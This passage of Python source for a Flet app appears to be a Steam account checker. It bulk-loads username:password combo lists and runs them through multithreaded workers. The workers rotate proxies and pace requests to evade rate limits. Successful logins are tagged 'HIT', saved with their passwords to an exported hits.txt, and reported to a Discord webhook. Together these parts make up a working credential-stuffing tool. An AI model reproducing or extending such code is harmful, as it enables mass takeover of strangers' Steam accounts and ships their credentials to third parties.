            toast("Could not read file path.", "#DC2626")
            return
        try:
            with open(fpath, "r", encoding="utf-8", errors="replace") as fh:
                entries = parse_bulk_steam_inputs(fh.read())
            bulk_state["file_entries"] = entries
            if len(entries) > 80:
                preview_lines = entries[:25] + [f"# ... (+{len(entries) - 25:,} more accounts loaded from {fobj.name})"]
                bulk_state["raw_input"] = "\n".join(preview_lines)
            else:
                bulk_state["raw_input"] = "\n".join(entries)
            bulk_state["file_label"] = f"Loaded: {fobj.name} ({len(entries):,} entries ready)"
            bulk_state["total"] = len(entries)
            bulk_state["processed"] = 0
            bulk_state["working"] = 0
            bulk_state["failed"] = 0
            bulk_state["total_games"] = 0
            bulk_state["status_msg"] = f"Ready to check {len(entries):,} accounts from {fobj.name}."
            render_active_screen()
            toast(f"Imported {len(entries):,} entries!", "#059669")
        except Exception as err:
            toast(f"File error: {err}", "#DC2626")

    def _save_export_locally(filename, text_data):
        safe_name = re.sub(r"[^A-Za-z0-9._-]+", "_", (filename or "export.txt")).strip("._") or "export.txt"
        candidates = [
            "/storage/emulated/0/Download/SteamChecker",
            "/sdcard/Download/SteamChecker",
            os.path.join(os.path.expanduser("~"), "SteamChecker_Exports"),
            os.path.join(os.getcwd(), "SteamChecker_Exports"),
        ]
        for folder in candidates:
            try:
                os.makedirs(folder, exist_ok=True)
                fpath = os.path.join(folder, safe_name)
                with open(fpath, "w", encoding="utf-8") as fh:
                    fh.write(text_data)
                return fpath
            except Exception:
                continue
        return None

    def on_export_saved(e: ft.FilePickerResultEvent):
        if not e.path:
            return
        p = str(e.path)
        # On Android, Flet 0.28.3 FilePicker.save_file returns SAF virtual paths like '/document/5851'
        if p.startswith("/document/") or p.startswith("content://"):
            saved_path = export_buf.get("last_path") or _save_export_locally(export_buf.get("filename", "export.txt"), export_buf["text"])
            if saved_path:
                toast(f"Saved to {saved_path} & copied!", "#059669")
            else:
                toast("Copied to clipboard! (Android scoped storage blocked direct file write)", "#059669")
            return
        try:
            with open(p, "w", encoding="utf-8") as fh:
                fh.write(export_buf["text"])
            toast(f"Exported to {os.path.basename(p)}!", "#059669")
        except Exception:
            saved_path = export_buf.get("last_path") or _save_export_locally(export_buf.get("filename", "export.txt"), export_buf["text"])
            if saved_path:
                toast(f"Saved to {saved_path} & copied!", "#059669")
            else:
                toast("Copied to clipboard!", "#059669")

    def on_proxy_file_picked(e: ft.FilePickerResultEvent):
        if not e.files:
            return
        fpath = getattr(e.files[0], "path", None)
        if not fpath:
            toast("Could not read proxy file path.", "#DC2626")
            return
        try:
            proxies = []
            with open(fpath, "r", encoding="utf-8", errors="ignore") as fh:
                for line in fh:
                    s = line.strip()
                    if s and not s.startswith("#"):
                        proxies.append(normalize_proxy_url(s))
            proxy_cfg["list"] = proxies
            app_settings["proxy_mode"] = "list" if proxies else "direct"
            persist_proxy()
            persist_settings()
            render_active_screen()
            toast(f"Loaded {len(proxies)} proxies!", "#059669")
        except Exception as err:
            toast(f"Proxy file error: {err}", "#DC2626")

    bulk_picker = ft.FilePicker(on_result=on_bulk_file_picked)
    export_saver = ft.FilePicker(on_result=on_export_saved)
    proxy_picker = ft.FilePicker(on_result=on_proxy_file_picked)
    page.overlay.extend([bulk_picker, export_saver, proxy_picker])

    def trigger_export(text_data, label, filename):
        if not (text_data or "").strip():
            toast("Nothing to export.", "#D97706")
            return
        export_buf["text"] = text_data
        export_buf["filename"] = filename
        page.set_clipboard(text_data)
        saved_path = _save_export_locally(filename, text_data)
        export_buf["last_path"] = saved_path

        is_mobile = page.platform in (ft.PagePlatform.ANDROID, ft.PagePlatform.IOS)
        if is_mobile:
            if saved_path:
                toast(f"{label} saved to {saved_path} & copied!", "#059669")
            else:
                toast(f"{label} copied to clipboard!", "#059669")
            return

        if saved_path:
            toast(f"{label} copied! Choose folder to save...", "#059669")
        try:
            export_saver.save_file(dialog_title=f"Save {filename}", file_name=filename, allowed_extensions=["txt"])
        except Exception:
            if saved_path:
                toast(f"Saved to {saved_path}!", "#059669")

    # ---------- Core Actions ----------
    def run_single_check(e=None):
        if single_state["busy"]:
            return
        raw = (single_state["input_text"] or "").strip()
        if not raw:
            toast("Enter a SteamID64, Profile URL, Vanity, or username:password.", "#D97706")
            return

        single_state["busy"] = True
        single_state["ok"] = None
        single_state["game_query"] = ""
        single_state["msg"] = "Checking account status & owned games..."
        render_shell_header()
        render_active_screen()

        def _w():
            try:
                rot = build_active_rotator()
                acc = check_steam_account(
                    raw,
                    api_key=steam_api_cfg["key"],
                    use_cache=True,
                    proxy_url=rot.next(),
                    timeout=app_settings["timeout"],
                    level_threshold=app_settings["level_threshold"],
                    paid_threshold=app_settings["paid_threshold"],
                )
                saved_db.save_account(acc)
                single_state["account"] = acc
                single_state["ok"] = True
                tag = "HIT" if acc.get("auth_mode") else "WORKING"
                single_state["msg"] = f"{tag} • {acc['persona_name']} • {acc.get('plan') or acc['games_note']}"
                toast(f"{tag}: {acc['persona_name']} ({acc['games_count']} games)", "#059669")

                ok, _ = dispatch_cv2_reports("Single Check", account=acc)
                if ok:
                    single_state["msg"] += " • CV2 sent."
            except SteamAPIError as err:
                single_state["account"] = None
                single_state["ok"] = False
                single_state["msg"] = scrub_secrets(str(err), [steam_api_cfg["key"]])
                toast(single_state["msg"], "#DC2626")
            finally:
                single_state["busy"] = False
                render_shell_header()
                render_active_screen()

        threading.Thread(target=_w, daemon=True).start()

    def run_bulk_check(e=None):
        if bulk_state["active"]:
            toast("Bulk check is already running.", "#D97706")
            return

        if bulk_state.get("file_entries"):
            entries = list(bulk_state["file_entries"])
        else:
            entries = parse_bulk_steam_inputs(bulk_state["raw_input"])
            # If user pasted a huge list directly, move it to file_entries & trim TextField preview so Android doesn't freeze
            if len(entries) > 80:
                bulk_state["file_entries"] = entries
                bulk_state["raw_input"] = "\n".join(
                    entries[:25] + [f"# ... (+{len(entries) - 25:,} more accounts queued)"]
                )

        if not entries:
            toast("Paste entries or import a .txt file first.", "#D97706")
            return

        bulk_state.update({
            "active": True,
            "cancel": False,
            "total": len(entries),
            "processed": 0,
            "working": 0,
            "failed": 0,
            "total_games": 0,
            "results": [],
            "hits": [],
            "status_msg": f"Starting bulk check for {len(entries):,} accounts...",
        })
        render_shell_header()
        render_active_screen()

        def _w():
            try:
                rot = build_active_rotator()
                workers = max(1, min(16, int(app_settings.get("workers", 4) or 4)))
                delay = max(0.0, float(app_settings.get("check_delay", 0.6) or 0.0))
                timeout_s = int(app_settings.get("timeout", 20) or 20)
                lvl_th = app_settings["level_threshold"]
                paid_th = app_settings["paid_threshold"]
                api_k = steam_api_cfg["key"]
                px_u = proxy_cfg["url"]

                work_q = queue.Queue()
                for idx, raw_line in enumerate(entries, 1):
                    work_q.put((idx, raw_line))

                state_lock = threading.Lock()
                pace_lock = threading.Lock()
                pace_state = {"next_slot": 0.0}
                ui_state = {"last_refresh": 0.0}

                def _maybe_refresh_ui(force=False):
                    now = time.monotonic()
                    if force or (now - ui_state["last_refresh"]) >= 0.35:
                        ui_state["last_refresh"] = now
                        render_active_screen()

                def _sleep_cancelable(seconds):
                    end_t = time.monotonic() + seconds
                    while not bulk_state["cancel"]:
                        rem = end_t - time.monotonic()
                        if rem <= 0:
                            break
                        time.sleep(min(0.1, rem))

                def _worker_loop():
                    while not bulk_state["cancel"]:
                        try:
                            idx, raw_line = work_q.get_nowait()
                        except queue.Empty:
                            break

                        try:
                            # Global pacing across workers without blocking result collection
                            if delay > 0:
                                with pace_lock:
                                    now_m = time.monotonic()
                                    wait_s = max(0.0, pace_state["next_slot"] - now_m)
                                    pace_state["next_slot"] = max(now_m, pace_state["next_slot"]) + delay
                                if wait_s > 0:
                                    _sleep_cancelable(wait_s)
                                    if bulk_state["cancel"]:
                                        break

                            combo = parse_combo_credentials(raw_line)
                            label = combo[0] if combo else raw_line[:24]
                            try:
                                acc = check_steam_account(
                                    raw_line,
                                    api_key=api_k,
                                    use_cache=True,
                                    proxy_url=rot.next(),
                                    timeout=timeout_s,
                                    level_threshold=lvl_th,
                                    paid_threshold=paid_th,
                                )
                                saved_db.save_account(acc)
                                g_prev = (
                                    ", ".join(acc["games_names"][:4]) + ("..." if len(acc["games_names"]) > 4 else "")
                                    if acc["games_names"]
                                    else acc["games_note"]
                                )
                                item = {
                                    "ok": True,
                                    "has_value": bool(acc.get("has_value")),
                                    "username": acc.get("username", ""),
                                    "password": acc.get("password", ""),
                                    "name": acc["persona_name"],
                                    "sid": acc["steamid64"] or "—",
                                    "games": acc["games_count"],
                                    "games_list": acc.get("games_list", []),
                                    "names": acc["games_names"],
                                    "plan": acc.get("plan", ""),
                                    "guard": acc.get("guard", "N/A"),
                                    "preview": f"{acc.get('plan', '')} • {g_prev}" if acc.get("plan") else g_prev,
                                }
                                # Send individual Accountinfo.txt CV2 webhook for each working hit asynchronously
                                threading.Thread(
                                    target=lambda a=acc: dispatch_cv2_reports("Bulk Hit", account=a),
                                    daemon=True,
                                ).start()
                            except Exception as err:
                                item = {
                                    "ok": False,
                                    "has_value": False,
                                    "username": combo[0] if combo else "",
                                    "password": "",
                                    "name": label,
                                    "sid": "—",
                                    "games": 0,
                                    "games_list": [],
                                    "names": [],
                                    "plan": "",
                                    "guard": "—",
                                    "preview": scrub_secrets(str(err), [api_k, px_u]),
                                }

                            with state_lock:
                                bulk_state["processed"] += 1
                                if item["ok"]:
                                    bulk_state["working"] += 1
                                    bulk_state["total_games"] += item["games"]
                                    bulk_state["hits"].append(item)
                                else:
                                    bulk_state["failed"] += 1
                                bulk_state["results"].insert(0, item)
                                if len(bulk_state["results"]) > 60:
                                    bulk_state["results"].pop()
                                bulk_state["status_msg"] = (
                                    f"[{bulk_state['processed']:,}/{len(entries):,}] "
                                    f"{bulk_state['working']} hits • {bulk_state['failed']} bad/err • "
                                    f"{bulk_state['total_games']} games"
                                )
                                force_first = (bulk_state["processed"] == 1) or item["ok"]
                            _maybe_refresh_ui(force=force_first)
                        finally:
                            work_q.task_done()

                threads = [
                    threading.Thread(target=_worker_loop, daemon=True)
                    for _ in range(min(workers, len(entries)))
                ]
                for t in threads:
                    t.start()
                for t in threads:
                    t.join()

                if bulk_state["cancel"]:
                    bulk_state["status_msg"] = (
                        f"Stopped at {bulk_state['processed']:,} / {len(entries):,} • "
                        f"{bulk_state['working']} hits • {bulk_state['failed']} bad/err."
                    )
                    toast(f"Stopped at {bulk_state['processed']:,}/{len(entries):,}.", "#D97706")
                else:
                    bulk_state["status_msg"] = (
                        f"Done! {bulk_state['working']} working • {bulk_state['failed']} failed • "
                        f"{bulk_state['total_games']} total games."
                    )
                    toast(f"Bulk complete: {bulk_state['working']}/{bulk_state['total']} working!", "#059669")

                dispatch_cv2_reports(
                    "Bulk Check",
                    batch_stats={
                        "processed": bulk_state["processed"],
                        "working": bulk_state["working"],
                        "failed": bulk_state["failed"],
                        "total_games": bulk_state["total_games"],
                    },
                )
            finally:
                bulk_state["active"] = False
                bulk_state["cancel"] = False
                render_shell_header()
                render_active_screen()

        threading.Thread(target=_w, daemon=True).start()

    # ===================== SCREENS =====================
    def build_check_screen():
        th = T()
        acc = single_state["account"]
        g_names = acc["games_names"] if acc else []

        hero = glass_card(
            ft.Column(
                [
                    ft.Row(
                        [
                            ft.Container(
                                width=64,
                                height=64,
                                border_radius=18,
                                bgcolor="#2EFFFFFF",
                                border=ft.border.all(2, "#80FFFFFF"),
                                alignment=ft.alignment.center,
                                shadow=ft.BoxShadow(blur_radius=16, color="#40000000", offset=ft.Offset(0, 4)),
                                content=(
                                    ft.Image(src=acc["avatar"], width=60, height=60, border_radius=16, fit=ft.ImageFit.COVER)
                                    if (acc and acc.get("avatar"))
                                    else ft.Icon(ICONS.SPORTS_ESPORTS, color="#FFFFFF", size=32)
                                ),
                            ),
                            ft.Column(
                                [
                                    ft.Text(
                                        acc["persona_name"] if acc else "Steam Account Check",
                                        size=19,
                                        weight=ft.FontWeight.BOLD,
                                        color="#FFFFFF",
                                    ),
                                    ft.Text(
                                        acc["steamid64"] if acc else "Verify working status, games count & names",
                                        size=11,
                                        color="#E0F2FE",
                                        selectable=bool(acc),
                                    ),
                                    ft.Text(
                                        f"Checked: {acc['checked_at']}" if acc else "Keyless XML + Anti-429 Engine Ready",
                                        size=10,
                                        color="#BAE6FD",
                                    ),
                                ],
                                spacing=2,
                                expand=True,
                            ),
                        ],
                        spacing=12,
                    ),
                    ft.Row(
                        [
                            ft.Container(
                                expand=True,
                                bgcolor="#26FFFFFF",
                                border_radius=14,
                                padding=10,
                                border=ft.border.all(1, "#33FFFFFF"),
                                content=ft.Column(
                                    [
                                        ft.Text("ACCOUNT STATUS", size=9, color="#E0F2FE", weight=ft.FontWeight.BOLD),
                                        ft.Text("WORKING" if acc else "READY", size=14, color="#FFFFFF", weight=ft.FontWeight.BOLD),
                                    ],
                                    spacing=2,
                                ),
                            ),
                            ft.Container(
                                expand=True,
                                bgcolor="#26FFFFFF",
                                border_radius=14,
                                padding=10,
                                border=ft.border.all(1, "#33FFFFFF"),
                                content=ft.Column(
                                    [
                                        ft.Text("OWNED GAMES", size=9, color="#E0F2FE", weight=ft.FontWeight.BOLD),
                                        ft.Text(str(acc["games_count"]) if acc else "—", size=14, color="#FFFFFF", weight=ft.FontWeight.BOLD),
                                    ],
                                    spacing=2,
                                ),
                            ),
                        ],
                        spacing=10,
                    ),
                ],
                spacing=12,
            ),
            gradient=ft.LinearGradient(
                begin=ft.alignment.top_left,
                end=ft.alignment.bottom_right,
                colors=th["hero_ok_grad"] if acc else th["hero_grad"],
            ),
            border_color="#4DFFFFFF",
        )

        inp = glass_input(
            "SteamID64 / Profile URL / Vanity / username:password",
            value=single_state["input_text"],
            hint="e.g. 76561197960287930 or steamcommunity.com/id/gabelogannewell",
            prefix_icon=ICONS.SEARCH,
            on_change=lambda e: single_state.__setitem__("input_text", e.control.value or ""),
        )

        fb = ft.Container(visible=False)
        if single_state["msg"]:
            c = "#10B981" if single_state["ok"] is True else ("#EF4444" if single_state["ok"] is False else "#0EA5E9")
            fb_icon = ICONS.CHECK_CIRCLE if single_state["ok"] is True else (ICONS.ERROR_OUTLINE if single_state["ok"] is False else ICONS.HOURGLASS_TOP)
            fb = ft.Container(
                bgcolor=f"#1F{c[1:]}",
                border_radius=13,
                padding=11,
                border=ft.border.all(1, c),
                animate=ft.Animation(220, "easeOut"),
                content=ft.Row(
                    [
                        ft.Icon(fb_icon, color=c, size=17),
                        ft.Text(single_state["msg"], size=12, color=th["text_primary"], expand=True),
                    ],
                    spacing=8,
                ),
            )

        # Live filterable Games List inside the Owned Games card (no keyboard focus loss!)
        games_col = ft.Column(spacing=5)

        def populate_games():
            games_col.controls.clear()
            q = (single_state["game_query"] or "").strip().lower()
            if acc and g_names:
                filtered = [g for g in g_names if q in g.lower()] if q else g_names
                if not filtered:
                    games_col.controls.append(ft.Text(f"No games matching '{single_state['game_query']}'.", size=12, color=th["text_muted"]))
                else:
                    for i, gname in enumerate(filtered[:60], 1):
                        games_col.controls.append(
                            ft.Container(
                                bgcolor=th["surface_subtle"],
                                border_radius=10,
                                padding=ft.padding.symmetric(horizontal=10, vertical=7),
                                content=ft.Row(
                                    [
                                        ft.Text(f"{i:02d}", size=10, weight=ft.FontWeight.BOLD, color=th["accent"]),
                                        ft.Text(gname, size=12, color=th["text_primary"], expand=True),
                                    ],
                                    spacing=8,
                                ),
                            )
                        )
                    if len(filtered) > 60:
                        games_col.controls.append(
                            ft.Text(f"...and {len(filtered) - 60} more games (tap Export Games for full list).", size=11, color=th["accent"])
                        )
            elif acc:
                games_col.controls.append(ft.Text(acc["games_note"], size=12, color=th["text_muted"]))
            else:
                games_col.controls.append(
                    ft.Row(
                        [
                            ft.Icon(ICONS.VIDEOGAME_ASSET_OFF, size=18, color=th["text_muted"]),
                            ft.Text("Game names will appear here after checking an account.", size=12, color=th["text_muted"], expand=True),
                        ],
                        spacing=8,
                    )
                )

        populate_games()

        def on_game_search(e):
            single_state["game_query"] = e.control.value or ""
            populate_games()
            page.update()

        game_search_box = glass_input(
            "Filter Owned Games",
            value=single_state["game_query"],
            hint="Search game name...",
            prefix_icon=ICONS.FILTER_LIST,
            on_change=on_game_search,
        )

        metrics_card = ft.Container(visible=False)
        if acc:
            notable_list = acc.get("notable_games") or []
            lvl_val = str(acc["level"]) if acc.get("level", -1) >= 0 else "N/A"
            vac_val = str(acc["vac_bans"]) if acc.get("vac_bans", -1) >= 0 else "N/A"
            metric_children = [
                ft.Row(
                    [
                        stat_tile("GUARD", str(acc.get("guard", "N/A")), "#F59E0B" if acc.get("guard") not in ("None", "N/A") else "#10B981", icon=ICONS.SHIELD),
                        stat_tile("LEVEL", lvl_val, "#38BDF8", icon=ICONS.STAR_OUTLINE),
                        stat_tile("COUNTRY", str(acc.get("country", "N/A")), icon=ICONS.PUBLIC),
                    ],
                    spacing=6,
                ),
                ft.Row(
                    [
                        stat_tile("VAC BANS", vac_val, "#EF4444" if acc.get("vac_bans", 0) > 0 else "#10B981", icon=ICONS.GAVEL),
                        stat_tile("TRADE BAN", str(acc.get("trade_ban", "N/A")), "#EF4444" if acc.get("trade_ban") == "Yes" else "#10B981", icon=ICONS.SWAP_HORIZ),
                        stat_tile("LIMITED", str(acc.get("limited", "N/A")), icon=ICONS.LOCK_OUTLINE),
                    ],
                    spacing=6,
                ),
            ]
            if notable_list:
                pills = [
                    ft.Container(
                        bgcolor="#26F59E0B",
                        border=ft.border.all(1, "#66F59E0B"),
                        border_radius=999,
                        padding=ft.padding.symmetric(horizontal=9, vertical=4),
                        content=ft.Text(
                            f"⭐ {ng['name']} ({format_playtime(ng.get('playtime', 0))})",
                            size=11,
                            weight=ft.FontWeight.BOLD,
                            color="#FBBF24" if theme_state["name"] == "dark" else "#B45309",
                        ),
                    )
                    for ng in notable_list[:10]
                ]
                metric_children.extend([
                    ft.Divider(height=1, color=th["divider"]),
                    section_label("NOTABLE GAMES", ICONS.STAR),
                    ft.Row(pills, wrap=True, spacing=6, run_spacing=6),
                ])
            top5 = [g for g in (acc.get("games_list") or []) if g.get("playtime", 0) > 0][:5]
            if top5:
                top_str = " · ".join(f"{g['name']} ({format_playtime(g['playtime'])})" for g in top5)
                metric_children.append(ft.Text(f"Top Played: {top_str}", size=11, color=th["text_secondary"]))
            metrics_card = glass_card(ft.Column(metric_children, spacing=8), padding=14)

        stats_card = ft.Container(visible=False)
        if acc:
            st_data = acc.get("stats") or {}
            cls_data = acc.get("classification") or {}
            paid_c = st_data.get("paid_count", 0)
            free_c = st_data.get("free_count", 0)
            unk_c = st_data.get("unknown_count", 0)
            tot_g = max(1, paid_c + free_c + unk_c)
            paid_ratio = paid_c / tot_g
            paid_list = st_data.get("paid_games") or []
            free_list = st_data.get("free_games") or []
            unk_list = st_data.get("unknown_games") or []

            def _preview_rows(items, accent_col):
                if not items:
                    return [ft.Text("None verified", size=11, color=th["text_muted"])]
                out_r = []
                for g in items[:8]:
                    out_r.append(
                        ft.Row(
                            [
                                ft.Text(g["name"], size=11, color=th["text_primary"], expand=True),
                                ft.Text(format_playtime(g.get("playtime", 0)), size=10, color=accent_col, weight=ft.FontWeight.BOLD),
                            ],
                            spacing=6,
                        )
                    )
                if len(items) > 8:
                    out_r.append(ft.Text(f"+{len(items) - 8} more (see Accountinfo.txt)", size=10, color=th["text_muted"]))
                return out_r

            stats_card = glass_card(
                ft.Column(
                    [
                        ft.Row(
                            [
                                section_label("💎 ACCOUNT STATISTICS", ICONS.ANALYTICS),
                                badge_pill(cls_data.get("label", "Basic"), ok=True if cls_data.get("label") != "Basic" else None),
                            ],
                            alignment=ft.MainAxisAlignment.SPACE_BETWEEN,
                        ),
                        ft.Text(cls_data.get("criteria_text", ""), size=10, color=th["text_muted"]),
                        ft.Row(
                            [
                                stat_tile("PAID", str(paid_c), "#38BDF8", icon=ICONS.DIAMOND),
                                stat_tile("FREE", str(free_c), "#10B981", icon=ICONS.CARD_GIFTCARD),
                                stat_tile("UNKNOWN", str(unk_c), "#F59E0B", icon=ICONS.HELP_OUTLINE),
                            ],
                            spacing=6,
                        ),
                        ft.Row(
                            [
                                stat_tile("TOTAL TIME", format_playtime(st_data.get("total_playtime", 0)), icon=ICONS.SCHEDULE),
                                stat_tile("PLAYED", f"{st_data.get('played_games_count', 0)}/{acc['games_count']}", icon=ICONS.PLAY_CIRCLE_OUTLINE),
                            ],
                            spacing=6,
                        ),
                        ft.ProgressBar(value=paid_ratio, color="#38BDF8", bgcolor="#2610B981", border_radius=8),
                        ft.Divider(height=1, color=th["divider"]),
                        ft.Text(f"💎 PAID GAMES ({paid_c} • {format_playtime(st_data.get('paid_playtime', 0))})", size=11, weight=ft.FontWeight.BOLD, color="#38BDF8"),
                        *_preview_rows(paid_list, "#38BDF8"),
                        ft.Divider(height=1, color=th["divider"]),
                        ft.Text(f"🆓 FREE-TO-PLAY GAMES ({free_c} • {format_playtime(st_data.get('free_playtime', 0))})", size=11, weight=ft.FontWeight.BOLD, color="#10B981"),
                        *_preview_rows(free_list, "#10B981"),
                        *(
                            [
                                ft.Divider(height=1, color=th["divider"]),
                                ft.Text(f"❓ UNKNOWN CLASSIFICATION ({unk_c})", size=11, weight=ft.FontWeight.BOLD, color="#F59E0B"),
                                *_preview_rows(unk_list, "#F59E0B"),
                            ]
                            if unk_list
                            else []
                        ),
                        ft.Text(
                            "Informational library stats only — not a monetary or resale valuation.",
                            size=9,
                            color=th["text_muted"],
                            italic=True,
                        ),
                    ],
                    spacing=7,
                ),
                padding=14,
            )

        games_card_items = [
            ft.Row(
                [
                    ft.Row(
                        [
                            ft.Icon(ICONS.GAMES, color=th["accent"], size=18),
                            ft.Text(f"Owned Games ({acc['games_count'] if acc else 0})", size=14, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                        ],
                        spacing=6,
                    ),
                    badge_pill(acc["visibility"] if acc else "IDLE", ok=True if (acc and acc["visibility"] == "Public") else None),
                ],
                alignment=ft.MainAxisAlignment.SPACE_BETWEEN,
            ),
            ft.Divider(height=1, color=th["divider"]),
        ]
        if acc and len(g_names) > 5:
            games_card_items.append(game_search_box)
        games_card_items.extend([
            games_col,
            ft.Row(
                [
                    soft_btn(
                        "Accountinfo.txt",
                        ICONS.DOWNLOAD,
                        lambda _: trigger_export(
                            build_accountinfo_txt(acc) if acc else "",
                            "Accountinfo.txt",
                            "Accountinfo.txt",
                        ),
                        accent=True,
                    ),
                    soft_btn(
                        "Send CV2",
                        ICONS.SEND,
                        lambda _: (
                            toast("Check an account first.", "#D97706")
                            if not acc
                            else (
                                toast("Set your Discord Webhook URL in Settings first.", "#D97706")
                                if not (webhook_cfg.get("url") or "").strip().startswith("http")
                                else threading.Thread(
                                    target=lambda: toast(
                                        send_steam_cv2_webhook(webhook_cfg["url"], "Manual CV2 Report", account=acc, emojis=cv2_emojis)[1],
                                        "#059669",
                                    ),
                                    daemon=True,
                                ).start()
                            )
                        ),
                    ),
                ],
                spacing=8,
            ),
        ])

        return ft.Column(
            [
                section_label("STEAM CHECK", ICONS.BOLT),
                hero,
                glass_card(
                    ft.Column(
                        [
                            inp,
                            gradient_btn(
                                "Check Account & Games" if not single_state["busy"] else "Checking Steam...",
                                ICONS.BOLT,
                                ["#0284C7", "#2563EB", "#4F46E5"],
                                run_single_check,
                                loading=single_state["busy"],
                            ),
                            fb,
                        ],
                        spacing=10,
                    )
                ),
                metrics_card,
                stats_card,
                glass_card(ft.Column(games_card_items, spacing=10)),
            ],
            spacing=12,
            scroll=ft.ScrollMode.AUTO,
        )

    def build_bulk_screen():
        th = T()
        prog = (bulk_state["processed"] / bulk_state["total"]) if bulk_state["total"] > 0 else 0.0

        def _on_bulk_text_change(e):
            bulk_state["raw_input"] = e.control.value or ""
            bulk_state["file_entries"] = []

        inp = glass_input(
            "Bulk Steam Accounts (1 per line)",
            value=bulk_state["raw_input"],
            hint="Paste SteamID64, Profile URLs, Vanity names, or username:password lines...",
            multiline=True,
            min_lines=5,
            max_lines=8,
            on_change=_on_bulk_text_change,
        )

        cards = []
        if not bulk_state["results"]:
            cards.append(
                glass_card(
                    ft.Column(
                        [
                            ft.Container(
                                width=52,
                                height=52,
                                border_radius=16,
                                bgcolor=th["accent_soft"],
                                alignment=ft.alignment.center,
                                content=ft.Icon(ICONS.LAYERS_OUTLINED, color=th["accent"], size=26),
                            ),
                            ft.Text("No Bulk Results Yet", size=14, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                            ft.Text(
                                "Paste Steam accounts or import a .txt file above, then tap Start Bulk Check.",
                                size=11,
                                color=th["text_muted"],
                                text_align=ft.TextAlign.CENTER,
                            ),
                        ],
                        horizontal_alignment=ft.CrossAxisAlignment.CENTER,
                        spacing=6,
                    ),
                    padding=20,
                )
            )
        else:
            for r in bulk_state["results"]:
                cards.append(
                    glass_card(
                        ft.Row(
                            [
                                ft.Container(
                                    width=4,
                                    height=44,
                                    border_radius=99,
                                    bgcolor="#10B981" if r["ok"] else "#EF4444",
                                ),
                                ft.Column(
                                    [
                                        ft.Text(r["name"], size=13, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                                        ft.Text(f"{r['sid']} • {r['games']} games", size=10, color=th["text_muted"]),
                                        ft.Text(r["preview"], size=11, color=th["text_secondary"]),
                                    ],
                                    spacing=1,
                                    expand=True,
                                ),
                                badge_pill("WORKING" if r["ok"] else "FAILED", ok=r["ok"]),
                            ],
                            spacing=10,
                        ),
                        padding=12,
                        radius=16,
                    )
                )

        return ft.Column(
            [
                section_label("BULK CHECK", ICONS.LAYERS),
                glass_card(
                    ft.Column(
                        [
                            inp,
                            ft.Text(bulk_state["file_label"], size=11, color=th["text_muted"]),
                            ft.Row(
                                [
                                    ft.Container(
                                        expand=True,
                                        content=gradient_btn(
                                            "Start Bulk Check" if not bulk_state["active"] else "Checking...",
                                            ICONS.PLAY_ARROW,
                                            ["#0284C7", "#2563EB", "#4F46E5"],
                                            run_bulk_check,
                                            loading=bulk_state["active"],
                                        ),
                                    ),
                                    soft_btn(
                                        "Stop",
                                        ICONS.STOP,
                                        lambda _: (bulk_state.__setitem__("cancel", True), render_active_screen()),
                                        danger=True,
                                        expand=False,
                                        disabled=not bulk_state["active"],
                                    ),
                                ],
                                spacing=8,
                            ),
                            ft.Row(
                                [
                                    soft_btn(
                                        "Import .txt",
                                        ICONS.UPLOAD_FILE,
                                        lambda _: bulk_picker.pick_files(dialog_title="Import .txt", allow_multiple=False, allowed_extensions=["txt"]),
                                        accent=True,
                                    ),
                                    soft_btn(
                                        "Export hits.txt",
                                        ICONS.DOWNLOAD,
                                        lambda _: trigger_export(
                                            build_hits_txt_export(bulk_state["hits"] or bulk_state["results"])
                                            or (
                                                "\n".join(
                                                    f"{r['name']} | {r['sid']} | {'WORKING' if r['ok'] else 'FAILED'} | Games: {r['games']} | {r['preview']}"
                                                    for r in bulk_state["results"]
                                                ) + ("\n" if bulk_state["results"] else "")
                                            ),
                                            "hits.txt report",
                                            "hits.txt",
                                        ),
                                    ),
                                    soft_btn(
                                        "Clear",
                                        ICONS.CLEAR_ALL,
                                        lambda _: (
                                            bulk_state.update({"raw_input": "", "file_entries": [], "file_label": "No file loaded • 1 SteamID64 / URL / Vanity / username:password per line (.txt)", "results": [], "hits": [], "processed": 0, "total": 0, "working": 0, "failed": 0, "total_games": 0, "status_msg": "Cleared."}),
                                            render_active_screen(),
                                        ),
                                        danger=True,
                                        expand=False,
                                    ),
                                ],
                                spacing=6,
                            ),
                            ft.Row(
                                [
                                    stat_tile("TOTAL", f"{bulk_state['processed']}/{bulk_state['total']}", icon=ICONS.LIST_ALT),
                                    stat_tile("WORKING", str(bulk_state["working"]), "#10B981", icon=ICONS.CHECK_CIRCLE_OUTLINE),
                                    stat_tile("FAILED", str(bulk_state["failed"]), "#EF4444", icon=ICONS.ERROR_OUTLINE),
                                    stat_tile("GAMES", str(bulk_state["total_games"]), "#38BDF8", icon=ICONS.GAMES),
                                ],
                                spacing=6,
                            ),
                            ft.ProgressBar(
                                value=prog if bulk_state["total"] > 0 else None,
                                color=th["accent"],
                                bgcolor=th["surface_subtle"],
                                border_radius=8,
                                visible=bulk_state["active"] or bulk_state["processed"] > 0,
                            ),
                            ft.Text(bulk_state["status_msg"], size=12, color=th["text_secondary"], weight=ft.FontWeight.W_600),
                        ],
                        spacing=10,
                    ),
                    padding=15,
                ),
                section_label("BULK RESULTS", ICONS.FACT_CHECK),
                *cards,
            ],
            spacing=12,
            scroll=ft.ScrollMode.AUTO,
        )

    def build_saved_screen():
        th = T()
        mode = saved_filter["mode"]
        rows = saved_db.list_results(filter_mode=mode, limit=100)

        def _set_filter(m):
            saved_filter["mode"] = m
            render_active_screen()

        def _export_row(row_dict):
            try:
                acc_obj = json.loads(row_dict.get("report_json") or "{}")
            except Exception:
                acc_obj = row_dict
            trigger_export(build_accountinfo_txt(acc_obj), "Accountinfo.txt", "Accountinfo.txt")

        cards = []
        if not rows:
            cards.append(
                glass_card(
                    ft.Column(
                        [
                            ft.Icon(ICONS.BOOKMARK_BORDER, color=th["accent"], size=30),
                            ft.Text("No Saved Results", size=14, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                            ft.Text("Checked accounts are automatically saved in SQLite and preserved across APK updates.", size=11, color=th["text_muted"], text_align=ft.TextAlign.CENTER),
                        ],
                        horizontal_alignment=ft.CrossAxisAlignment.CENTER,
                        spacing=6,
                    ),
                    padding=20,
                )
            )
        else:
            for r in rows:
                is_banned = (r.get("vac_bans", 0) > 0) or (r.get("game_bans", 0) > 0) or str(r.get("trade_ban", "")).startswith("Yes")
                cards.append(
                    glass_card(
                        ft.Column(
                            [
                                ft.Row(
                                    [
                                        ft.Column(
                                            [
